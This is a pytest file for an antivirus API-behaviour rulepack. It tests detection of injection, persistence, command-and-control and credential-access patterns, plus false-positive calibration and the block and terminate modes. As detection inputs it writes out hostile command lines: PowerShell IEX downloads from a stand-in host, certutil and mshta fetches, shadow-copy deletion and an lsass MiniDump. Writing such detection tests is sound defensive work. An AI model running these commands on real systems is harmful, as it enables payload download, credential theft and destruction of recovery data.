from __future__ import annotations

import json
from typing import Any

import pytest

from dreamav.api_guard import normalize_api_call
from dreamav.guard import api_rulepack as rp
from dreamav.guard.api_defense import ApiDefenseManager
from dreamav.ipc import protocol as p

PUBLIC = r"C:\Users\Public\dropper.exe"
APPDATA_APP = r"C:\Users\Alice\AppData\Local\Programs\Vendor\app.exe"
PROGRAM_FILES_APP = r"C:\Program Files\Vendor\App\app.exe"
TOOLS_APP = r"C:\Tools\agent.exe"
VICTIM = r"C:\Windows\System32\victim.exe"


def _raw(api: str, *, image: str = PUBLIC, target_image: str = VICTIM,
         pid: int = 1000, target_pid: int = 2000, **extra: Any) -> dict[str, Any]:
    event: dict[str, Any] = {
        "api": api,
        "pid": pid,
        "create_time": 10,
        "target_pid": target_pid,
        "image": image,
        "target_image": target_image,
    }
    event.update(extra)
    return event


def _ctx(api: str, **kwargs: Any) -> dict[str, Any]:
    return normalize_api_call(_raw(api, **kwargs))


def _matched(context: dict[str, Any]) -> set[str]:
    return {row["rule_id"] for row in rp.evaluate_builtin_api_rules(context, limit=64)}


# ---------------------------------------------------------------------------
# Rule pack structure and static validation


def test_rulepack_has_at_least_200_valid_rules():
    rules = rp.BUILTIN_API_RULES
    assert len(rules) >= 200
    assert len(rules) == len(rp._RULES)
    ids: list[str] = []
    for rule in rules:
        validated = p.validate_rule(rule)
        assert validated["schema"] == "dreamav.rule.v1"
        assert validated["enabled"] is True
        rule_id = rule["id"]
        assert rule_id.startswith("dreamav.api.")
        assert rule_id.count(".") >= 3
        assert rule.get("events") == ["api_call"]
        assert isinstance(rule["condition"], dict)
        assert rule["dreamav"]["pack"] == "builtin-api"
        assert rule["dreamav"]["category"] in rule_id
        assert isinstance(rule["dreamav"]["score"], (int, float))
        ids.append(rule_id)
    assert len(ids) == len(set(ids))
    assert max(len(rule_id) for rule_id in ids) <= 128


def test_rulepack_metadata_has_no_duplicate_conditions_or_third_party_brands():
    conditions: dict[str, list[str]] = {}
    for rule in rp.BUILTIN_API_RULES:
        key = json.dumps(rule["condition"], sort_keys=True, ensure_ascii=False)
        conditions.setdefault(key, []).append(rule["id"])
    assert all(len(ids) == 1 for ids in conditions.values()), conditions

    blob = json.dumps(rp.BUILTIN_API_RULES, ensure_ascii=False).lower()
    for brand in ("360", "kaspersky", "火绒", "huorong", "冰盾", "冰点",
                  "kingsoft", "bitdefender", "卡巴斯基", "huorong"):
        assert brand not in blob


def test_rulepack_summary_matches_rules():
    summary = rp.rulepack_summary()
    assert summary["version"] == rp.API_RULEPACK_VERSION
    assert summary["namespace"] == rp.API_RULEPACK_NAMESPACE
    assert summary["count"] == len(rp.BUILTIN_API_RULES)
    assert len(summary["rules"]) == summary["count"]
    assert sum(summary["enforcements"].values()) == summary["count"]
    assert sum(summary["severities"].values()) == summary["count"]
    assert sum(summary["categories"].values()) == summary["count"]
    # 覆盖全部 13 个规则分类，且阻断/告警、严重度均有多层次分布。
    assert len(summary["categories"]) == 13
    assert summary["enforcements"]["block"] > 0
    assert summary["enforcements"]["alert"] > 0
    assert summary["severities"]["critical"] > 0
    assert summary["severities"]["medium"] > 0
    assert summary["severities"]["low"] > 0


def test_evaluate_rejects_non_api_call_context():
    assert rp.evaluate_builtin_api_rules({}) == []
    assert rp.evaluate_builtin_api_rules({"event": "file_scan"}) == []
    assert rp.evaluate_builtin_api_rules("not-a-dict") == []


# ---------------------------------------------------------------------------
# Positive coverage across operation families


@pytest.mark.parametrize(
    ("api", "kwargs", "expected"),
    [
        ("WriteProcessMemory",
         {"target_image": r"C:\Windows\System32\lsass.exe", "desired_access": 0x1FFFFF},
         "dreamav.api.memory_injection.remote_write_lsass"),
        ("WriteProcessMemory",
         {"target_image": VICTIM},
         "dreamav.api.memory_injection.remote_write_suspicious_caller"),
        ("CreateProcessW",
         {"command_line": "powershell.exe -NoP -EncodedCommand SQBFAFgA"},
         "dreamav.api.execution.cmd_powershell_encoded"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": "vssadmin.exe delete shadows /all /quiet"},
         "dreamav.api.impact.cmd_vssadmin_delete_shadows"),
        ("RegSetValueExW",
         {"registry_path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
          "value_name": "Updater", "value_data": r"C:\Users\Public\payload.exe"},
         "dreamav.api.persistence.reg_run_payload_suspicious_path"),
        ("CreateServiceW",
         {"service_action": "create", "service_name": "EvilSvc",
          "service_binary": r"C:\Users\Public\svc.exe"},
         "dreamav.api.service.service_create_public_binary"),
        ("DeleteService",
         {"image": TOOLS_APP, "service_action": "delete", "service_name": "windefend"},
         "dreamav.api.defense_tamper.service_delete_security"),
        ("DeleteFileW",
         {"image": TOOLS_APP, "file_path": r"C:\Windows\System32\ntoskrnl.exe"},
         "dreamav.api.impact.delete_boot_kernel_ntoskrnl"),
        ("DeleteFileW",
         {"image": TOOLS_APP, "file_path": r"C:\Windows\System32\lsass.exe"},
         "dreamav.api.impact.delete_core_system_lsass"),
        ("MoveFileExW",
         {"image": TOOLS_APP, "file_path": r"C:\Windows\System32\ntoskrnl.exe",
          "file_target": r"C:\Users\Public\ntoskrnl.bak"},
         "dreamav.api.impact.move_boot_kernel_ntoskrnl"),
        ("DeviceIoControl",
         {"file_path": r"\\.\PhysicalDrive0", "ioctl_code": 0x00070004},
         "dreamav.api.impact.ioctl_disk_write_data_untrusted"),
        ("LdrLoadDll",
         {"image": TOOLS_APP, "module": r"C:\Users\Public\evil.dll"},
         "dreamav.api.persistence.module_load_suspicious_public"),
        ("LdrLoadDll",
         {"image": TOOLS_APP, "module": r"C:\Users\Public\version.dll"},
         "dreamav.api.persistence.sideload_version"),
        ("NtLoadDriver",
         {"image": TOOLS_APP, "driver_path": r"C:\Users\Public\evil.sys"},
         "dreamav.api.rootkit.driver_load_public"),
        ("NtUnloadDriver",
         {"image": TOOLS_APP, "driver_service": "wdfilter"},
         "dreamav.api.defense_tamper.driver_unload_security"),
        ("URLDownloadToFileW",
         {"url": "http://45.77.1.2/payload.exe",
          "file_path": r"C:\Users\Public\payload.exe"},
         "dreamav.api.command_and_control.download_url_raw_ip_suspicious"),
        ("URLDownloadToFileW",
         {"url": "http://45.77.1.2/payload.exe",
          "file_path": r"C:\Users\Public\payload.exe"},
         "dreamav.api.execution.download_http_executable_suspicious"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "45.77.1.2", "network_port": 443},
         "dreamav.api.command_and_control.connect_raw_ip_host"),
        ("WinHttpConnect",
         {"network_host": "45.77.1.2", "network_port": 4444},
         "dreamav.api.command_and_control.connect_top_backdoor_port_suspicious"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "a1b2.duckdns.org", "network_port": 443},
         "dreamav.api.command_and_control.connect_suspicious_tunnel_domain"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "198.51.100.7", "network_port": 3389},
         "dreamav.api.lateral_movement.connect_remote_admin_port_any"),
        ("NtSetInformationThread",
         {"information_class": 17},
         "dreamav.api.defense_evasion.evasion_hide_thread_suspicious"),
        ("NtSetInformationProcess",
         {"information_class": 40, "information_value": 0x1234},
         "dreamav.api.defense_evasion.evasion_process_instrumentation_suspicious"),
        ("NtSetInformationThread",
         {"information_class": 29, "information_value": 1},
         "dreamav.api.defense_evasion.evasion_thread_break_suspicious"),
        ("CryptUnprotectData",
         {"size": 8192},
         "dreamav.api.credential_access.dpapi_suspicious_caller"),
        ("AdjustTokenPrivileges",
         {"privilege_mask": 0x1F},
         "dreamav.api.privilege_escalation.token_privilege_remote_debug"),
        ("AdjustTokenPrivileges",
         {"image": TOOLS_APP, "privilege_mask": 0x1F, "target_pid": 1000},
         "dreamav.api.privilege_escalation.token_privilege_debug_any"),
        ("CreateFileW",
         {"pipe_name": r"\\.\pipe\lsarpc"},
         "dreamav.api.lateral_movement.pipe_open_lsarpc_suspicious"),
        ("CreateNamedPipeW",
         {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\lsarpc"},
         "dreamav.api.lateral_movement.pipe_create_lsarpc_untrusted"),
        ("ImpersonateLoggedOnUser",
         {},
         "dreamav.api.privilege_escalation.token_use_suspicious_caller"),
    ],
)
def test_rulepack_matches_high_risk_api_behaviors(api: str, kwargs: dict[str, Any],
                                                  expected: str):
    matched = _matched(_ctx(api, **kwargs))
    assert expected in matched, sorted(matched)


def test_rulepack_matches_disk_write_and_write_access_cases():
    raw_disk = _matched(_ctx("CreateFileW", operation="device_open",
                             file_path=r"\\.\PhysicalDrive0",
                             desired_access=0xC0000002))
    assert "dreamav.api.impact.device_rawdisk_write_suspicious" in raw_disk
    assert "dreamav.api.impact.device_rawdisk_write" in raw_disk

    script_dl = _matched(_ctx(
        "CreateProcessW",
        command_line=("powershell -nop -c \"IEX (New-Object Net.WebClient)."
                      "DownloadString('http://example.test/a.ps1')\"")))
    assert "dreamav.api.execution.cmd_powershell_iex" in script_dl


def test_rulepack_catches_lolbin_command_lines():
    assert "dreamav.api.execution.cmd_certutil_download" in _matched(_ctx(
        "CreateProcessW",
        command_line="certutil.exe -urlcache -split -f http://example.test/a.exe C:\\temp\\a.exe"))
    assert "dreamav.api.execution.cmd_mshta_remote" in _matched(_ctx(
        "CreateProcessW", command_line="mshta.exe http://example.test/a.hta"))
    assert "dreamav.api.persistence.cmd_schtasks_create" in _matched(_ctx(
        "CreateProcessW",
        command_line="schtasks.exe /create /tn Updater /tr C:\\Users\\Public\\a.exe /sc minute"))
    assert "dreamav.api.credential_access.cmd_lsass_dump" in _matched(_ctx(
        "CreateProcessW",
        command_line="rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 123 C:\\Users\\Public\\lsass.dmp full"))


# ---------------------------------------------------------------------------
# Negative / low-false-positive calibration


@pytest.mark.parametrize(
    ("api", "kwargs"),
    [
        ("CryptUnprotectData", {"image": APPDATA_APP, "size": 2048}),
        ("CryptUnprotectData", {"image": PROGRAM_FILES_APP, "size": 8192}),
        ("CreateNamedPipeW", {"image": APPDATA_APP, "pipe_name": r"\\.\pipe\myapp-1234"}),
        ("CreateFileW", {"image": APPDATA_APP, "pipe_name": r"\\.\pipe\myapp-1234"}),
        ("WinHttpConnect", {"image": PROGRAM_FILES_APP, "network_host": "update.vendor.com",
                            "network_port": 443}),
        ("WinHttpConnect", {"image": PROGRAM_FILES_APP, "network_host": "93.184.216.34",
                            "network_port": 443}),
        ("RegSetValueExW",
         {"image": APPDATA_APP, "registry_path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
          "value_name": "VendorApp", "value_data": APPDATA_APP}),
        ("CreateServiceW",
         {"image": PROGRAM_FILES_APP, "service_action": "create", "service_name": "VendorSvc",
          "service_binary": PROGRAM_FILES_APP}),
        ("NtSetInformationThread", {"image": PROGRAM_FILES_APP, "information_class": 17}),
        ("NtSetInformationProcess", {"image": PROGRAM_FILES_APP, "information_class": 40,
                                     "information_value": 0x1234}),
        ("LdrLoadDll", {"image": PROGRAM_FILES_APP,
                        "module": r"C:\Program Files\Vendor\App\plugins\helper.dll"}),
        ("DeleteFileW", {"image": APPDATA_APP,
                         "file_path": r"C:\Users\Alice\AppData\Local\Temp\cache.tmp"}),
        ("DeviceIoControl", {"image": PROGRAM_FILES_APP,
                             "file_path": r"\\.\PhysicalDrive0", "ioctl_code": 0x00070004}),
        ("CreateProcessW", {"image": APPDATA_APP,
                            "command_line": "powershell.exe -NoProfile -File .\\build.ps1"}),
    ],
)
def test_rulepack_does_not_flag_normal_application_behavior(api: str, kwargs: dict[str, Any]):
    matched = _matched(_ctx(api, **kwargs))
    assert matched == set(), sorted(matched)


def test_rulepack_does_not_flag_kernel_owned_registry_or_service_maintenance():
    # Windows 自身组件（Program Files / Windows 目录）维护 Defender/服务配置不触发通用拦截。
    assert _matched(_ctx(
        "RegSetValueExW",
        image=r"C:\Program Files\Windows Defender\MsMpEng.exe",
        registry_path=r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware",
        value_name="DisableAntiSpyware", value_data="1")) == set()
    assert _matched(_ctx(
        "ChangeServiceConfigW",
        image=r"C:\Windows\System32\services.exe",
        service_action="config", service_name="windefend",
        service_binary=r"C:\Program Files\Windows Defender\MsMpEng.exe")) == set()


# ---------------------------------------------------------------------------
# ApiDefenseManager integration


def test_manager_status_exposes_builtin_rulepack_and_toggle():
    manager = ApiDefenseManager()
    status = manager.status()
    assert status["builtin_api_rules"] is True
    assert status["api_rules"]["enabled"] is True
    assert status["api_rules"]["namespace"] == rp.API_RULEPACK_NAMESPACE
    assert status["api_rules"]["count"] == len(rp.BUILTIN_API_RULES)
    assert status["api_rules"]["stats"]["matches"] == 0
    status = manager.configure({"builtin_api_rules": False})
    assert status["builtin_api_rules"] is False
    assert status["api_rules"]["enabled"] is False
    with pytest.raises(ValueError):
        manager.configure({"builtin_api_rules": "yes"})


def test_manager_emits_rulepack_event_and_cooldown():
    emitted: list[dict[str, Any]] = []
    manager = ApiDefenseManager(on_event=emitted.append)
    raw = _raw("WinHttpConnect", image=TOOLS_APP, network_host="45.77.1.2",
               network_port=443)
    first = manager.ingest_event(raw, now=100.0)
    assert first["ok"] is True
    assert first["events"] and len(emitted) == 1
    event = emitted[0]
    p.validate_event(event)
    assert event["object"]["rule_id"] == "dreamav.api.command_and_control.connect_raw_ip_host"
    assert event["object"]["rule_category"] == "command_and_control"
    assert event["object"]["rule_enforcement"] == "alert"
    assert "dreamav-api-rulepack" in event["labels"]
    assert any(label.startswith("rule:dreamav.api.") for label in event["labels"])

    second = manager.ingest_event(raw, now=101.0)
    assert second["ok"] is True
    assert second["events"] == []
    assert len(emitted) == 1
    stats = manager.status()["stats"]
    assert stats["rule_matches"] >= 1
    assert stats["rule_findings"] >= 1
    assert stats["rule_suppressed_cooldown"] >= 1
    rule_counts = manager.status()["api_rules"]["stats"]["rule_counts"]
    assert rule_counts["dreamav.api.command_and_control.connect_raw_ip_host"] == 1

    manager.reset()
    after_reset = manager.status()
    assert after_reset["stats"]["rule_findings"] == 0
    assert after_reset["api_rules"]["stats"]["rule_counts"] == {}


def test_manager_protect_mode_blocks_synchronous_rule_hit():
    manager = ApiDefenseManager({"mode": "protect"})
    result = manager.handle_api_call(_raw("LdrLoadDll", image=TOOLS_APP,
                                          module=r"C:\Users\Public\evil.dll"))
    assert result["ok"] is True
    assert result["decision"]["action"] == "block"
    assert result["decision"]["block"] is True
    assert result["decision"]["rule_id"] == "dreamav.api.persistence.module_load_suspicious_public"
    assert result["event"]["object"]["rule_enforcement"] == "block"


def test_manager_protect_mode_auto_terminates_async_critical_rule_hit():
    manager = ApiDefenseManager({"mode": "protect", "auto_terminate": True})
    result = manager.ingest_event(_raw("LdrLoadDll", image=TOOLS_APP,
                                       module=r"C:\Users\Public\evil.dll"))
    assert result["ok"] is True
    assert result["decision"]["action"] == "terminate"
    assert result["decision"]["terminate"] is True
    assert result["decision"]["rule_id"] == "dreamav.api.persistence.module_load_suspicious_public"


def test_manager_monitor_mode_never_blocks_and_disable_skips_rules():
    monitor = ApiDefenseManager()
    result = monitor.handle_api_call(_raw("LdrLoadDll", image=TOOLS_APP,
                                          module=r"C:\Users\Public\evil.dll"))
    assert result["decision"]["action"] == "alert"
    assert result["decision"]["block"] is False

    disabled_rules = ApiDefenseManager({"mode": "protect", "builtin_api_rules": False})
    off = disabled_rules.handle_api_call(_raw("LdrLoadDll", image=TOOLS_APP,
                                              module=r"C:\Users\Public\evil.dll"))
    assert off["events"] == []
    assert off["decision"].get("block") is False

    disabled_all = ApiDefenseManager({"enabled": False})
    ignored = disabled_all.ingest_event(_raw("LdrLoadDll", image=TOOLS_APP,
                                             module=r"C:\Users\Public\evil.dll"))
    assert ignored["ignored"] is True
    assert ignored["events"] == []


def test_manager_allow_images_and_allow_pids_skip_rulepack():
    manager = ApiDefenseManager({"allow_images": [r"C:\Tools\*"]})
    result = manager.ingest_event(_raw("WinHttpConnect", image=TOOLS_APP,
                                       network_host="45.77.1.2", network_port=443))
    assert result["events"] == []
    assert manager.status()["stats"]["rule_findings"] == 0

    pid_manager = ApiDefenseManager({"allow_pids": [1000]})
    result = pid_manager.ingest_event(_raw("WinHttpConnect", image=TOOLS_APP,
                                           network_host="45.77.1.2", network_port=443))
    assert result["events"] == []
    assert pid_manager.status()["stats"]["rule_findings"] == 0


def test_manager_skips_rulepack_for_unknown_or_kernel_caller_events():
    manager = ApiDefenseManager()
    unknown = manager.ingest_event(_raw("WinHttpConnect", image="",
                                        network_host="45.77.1.2", network_port=443))
    assert unknown["events"] == []
    kernel = manager.ingest_event(_raw("WinHttpConnect", image=TOOLS_APP,
                                       network_host="45.77.1.2", network_port=443,
                                       kernel_caller=True))
    assert kernel["events"] == []
    assert manager.status()["stats"]["rule_findings"] == 0